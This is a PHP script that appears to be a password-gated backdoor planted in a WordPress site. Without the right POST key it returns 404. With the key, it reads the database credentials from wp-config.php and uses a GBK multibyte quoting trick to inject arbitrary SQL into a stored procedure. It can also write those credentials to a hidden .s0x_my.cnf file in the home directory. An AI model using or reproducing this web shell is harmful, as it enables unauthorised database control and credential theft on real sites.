<?php
if (!hash_equals('a7f10468bc7fffe332f8b614fc350deb82af1a4267988f3f152e92f57d90167b', hash('sha256', $_POST['k'] ?? ''))) { http_response_code(404); exit; }
header('Content-Type: text/plain'); mysqli_report(MYSQLI_REPORT_OFF);
$c = file_get_contents(dirname(__DIR__) . '/wp-config.php'); $g = function ($n) use ($c) { return preg_match('/define\\(\\s*[\'"]' . $n . '[\'"]\\s*,\\s*[\'"](.*?)[\'"]\\s*\\)/', $c, $m) ? stripslashes($m[1]) : null; };
$db = @new mysqli($g('DB_HOST'), $g('DB_USER'), $g('DB_PASSWORD'), $g('DB_NAME')); if ($db->connect_errno) { echo $db->connect_error; exit; }
$db->set_charset('gbk'); $m = "\xbf\x5c"; $inj = $_POST['inj'];
$db->query('DROP PROCEDURE IF EXISTS s0x_g');
$q = "CREATE PROCEDURE s0x_g() SELECT '" . $m . "' AS a -- ';;" . $inj . ";;-- ";
echo $db->query($q) ? 'created' : 'ERR ' . $db->error, "\n";
$db->query("SET character_set_results=binary"); $r = $db->query('SHOW CREATE PROCEDURE s0x_g'); $x = $r ? $r->fetch_assoc() : null;
echo 'charset ', $x['character_set_client'] ?? '-', ' stored: ', json_encode($x['Create Procedure'] ?? null, JSON_INVALID_UTF8_SUBSTITUTE), "\n", 'hex head: ', bin2hex(substr($x['Create Procedure'] ?? '', -strlen($q) + 28, 40)), "\n";
if (!empty($_POST['out'])) { file_put_contents('/home/' . get_current_user() . '/.s0x_my.cnf', "[client]\nuser=" . $g('DB_USER') . "\npassword=\"" . $g('DB_PASSWORD') . "\"\nhost=" . $g('DB_HOST') . "\n"); chmod('/home/' . get_current_user() . '/.s0x_my.cnf', 0600); echo 'db ', $g('DB_NAME'), "\n"; }
